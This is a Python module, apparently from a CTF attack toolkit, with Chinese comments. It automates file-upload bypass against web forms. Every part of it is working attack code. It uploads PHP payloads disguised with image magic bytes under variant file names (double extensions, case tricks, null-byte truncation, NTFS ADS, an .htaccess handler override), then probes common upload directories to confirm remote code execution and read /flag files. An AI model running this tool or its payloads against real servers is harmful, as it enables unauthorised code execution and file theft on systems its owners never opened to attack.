"""文件上传绕过：后缀 / Content-Type / 魔术字节 / 大小写 / .htaccess / 路径分割。

命中判据很硬：上传后访问返回我们自己 echo 的 CTFXOK9（说明 PHP 被解析），
或者直接带出 /flag 内容。
"""
from __future__ import annotations

import re
import urllib.parse
import uuid

from .util import Budget, hit, say, step, trim, warn
from .web import Session

PHP = "<?php echo 'CTFXOK9';echo @file_get_contents('/flag');echo @file_get_contents('/flag.txt');"
PNG = b"\x89PNG\r\n\x1a\n"
GIF = b"GIF89a"
JPEG = b"\xff\xd8\xff\xe0"

VARIANTS = [
    ("a.php", "image/png", PNG, ".php + png 头"),
    ("a.php.jpg", "image/png", PNG, "双扩展名"),
    ("a.pHp", "image/png", PNG, "大小写"),
    ("a.php5", "image/png", PNG, "php5"),
    ("a.phtml", "image/png", PNG, "phtml"),
    ("a.pht", "image/png", PNG, "pht"),
    ("a.jpg", "image/jpeg", JPEG, "jpg 头 + php 代码"),
    ("a.gif", "image/gif", GIF, "gif 头 + php 代码"),
    ("a.php%00.jpg", "image/jpeg", JPEG, "00 截断"),
    ("a.jpg/.php", "image/jpeg", JPEG, "路径分割"),
    ("a.php::$DATA", "image/png", PNG, "NTFS ADS"),
    (".htaccess", "text/plain", b"AddType application/x-httpd-php .jpg\n", "htaccess 重定义"),
]

PATH_RE = re.compile(r"""(?:src|href|url|path)=["']?(/[\w./@-]+\.(?:php\d?|phtml|pht|jpe?g|gif|png))""", re.I)


def multipart(field: str, filename: str, ctype: str, content: bytes,
              extra: dict | None = None) -> tuple[bytes, str]:
    b = uuid.uuid4().hex
    parts = []
    for k, v in (extra or {}).items():
        parts.append(f"--{b}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode())
    parts.append(
        f"--{b}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\n"
        f"Content-Type: {ctype}\r\n\r\n".encode() + content + b"\r\n"
    )
    parts.append(f"--{b}--\r\n".encode())
    return b"".join(parts), f"multipart/form-data; boundary={b}"


class Upload:
    def __init__(self, url: str, budget: float = 90, out=None, sess: Session | None = None,
                 field: str = "", action: str = ""):
        self.url = url
        self.sess = sess or Session()
        self.budget = Budget(budget)
        self.out = out
        self.field = field
        self.action = action
        self.extra: dict = {}

    def locate(self, page: str) -> tuple[str, str, str]:
        """返回 (action, field, 其他隐藏字段)。"""
        act = self.action
        if not act:
            forms = re.findall(r"<form\b[^>]*>.*?</form>", page, re.I | re.S)
            for f in forms:
                if re.search(r"type=['\"]?file", f, re.I):
                    m = re.search(r"action\s*=\s*(?:\"([^\"]*)\"|'([^']*)'|([^\s>]+))", f, re.I)
                    act = next((g for g in (m.groups() if m else ()) if g), "") or self.url
                    self.action = act
                    break
        if not self.field:
            m = re.search(r"<input[^>]*type=['\"]?file['\"]?[^>]*>", page, re.I)
            if m:
                n = re.search(r"name\s*=\s*(?:\"([^\"]*)\"|'([^']*)'|([^\s>]+))", m.group(0), re.I)
                self.field = next((g for g in (n.groups() if n else ()) if g), "file")
        act = self.action or self.url
        act = urllib.parse.urljoin(self.url, act)      # 表单 action 常是相对路径
        self.action = act
        return act, self.field or "file", ""

    def run_all(self) -> dict:
        step(f"文件上传 {self.url}")
        page = self.sess.get(self.url).text
        action, field, _ = self.locate(page)
        say(f"  上传点 {trim(action, 70)}  字段 {field}")
        if not re.search(r"type=['\"]?file", page, re.I):
            warn("页面里没找到 file 输入框（可能需登录 / 在别的路径）")
        for name, ctype, magic, desc in VARIANTS:
            if self.budget.over(3):
                warn("预算不足，停止上传")
                break
            content = magic + PHP.encode() if name != ".htaccess" else PHP.encode()
            body, ct = multipart(field, name, ctype, content, self.extra or None)
            r = self.sess.post(action, data=body,
                               headers={"Content-Type": ct, "Referer": self.url})
            txt = r.text or ""
            saved = re.findall(
                r"((?:/|uploads/|upload/|files/|up/)[^\"'\s<>]+\.(?:php\d?|phtml|pht|jpe?g|gif|png))", txt)
            cands = [u for u in saved if name.split("/")[0] in u] or saved
            for base in ("/upload/", "/uploads/", "/files/", "/static/", "/img/", "/"):
                cands.append(base + name)
            if ".htaccess" in name:
                say("  .htaccess 已上传，后续 jpg 可能被解析（需再试 a.jpg）")
                continue
            hit_ok = False
            for u in dict.fromkeys(cands):
                if u.startswith("http"):
                    url = u
                else:
                    dirbase = re.match(r"https?://[^?#]+/", action).group(0)
                    url = dirbase + u.lstrip("/")
                rr = self.sess.get(url)
                if "CTFXOK9" in (rr.text or ""):
                    hit(f"上传解析成功 [{desc}] {url}")
                    got = self.out.harvest(rr.text) if self.out else []
                    if got:
                        hit(f"文件上传 -> RCE -> {' '.join(got)}")
                    return {"ok": True, "desc": desc, "url": url, "flags": got}
                if rr.status == 200 and len(rr.text or "") > 40 and "<?php" in (rr.text or ""):
                    say(f"  ~ {url} 返回源码未解析（{desc}），文件确实落地了")
                    hit_ok = True
            if hit_ok:
                say(f"  {desc} 落地但未解析，继续试其他后缀")
            else:
                msg = re.sub(r"\s+", " ", txt)[:80]
                say(f"  {desc:<22} {r.status} {len(txt):>6}B {trim(msg, 50)}")
        warn("上传未拿到 RCE，看响应与落地路径")
        return {"ok": False}
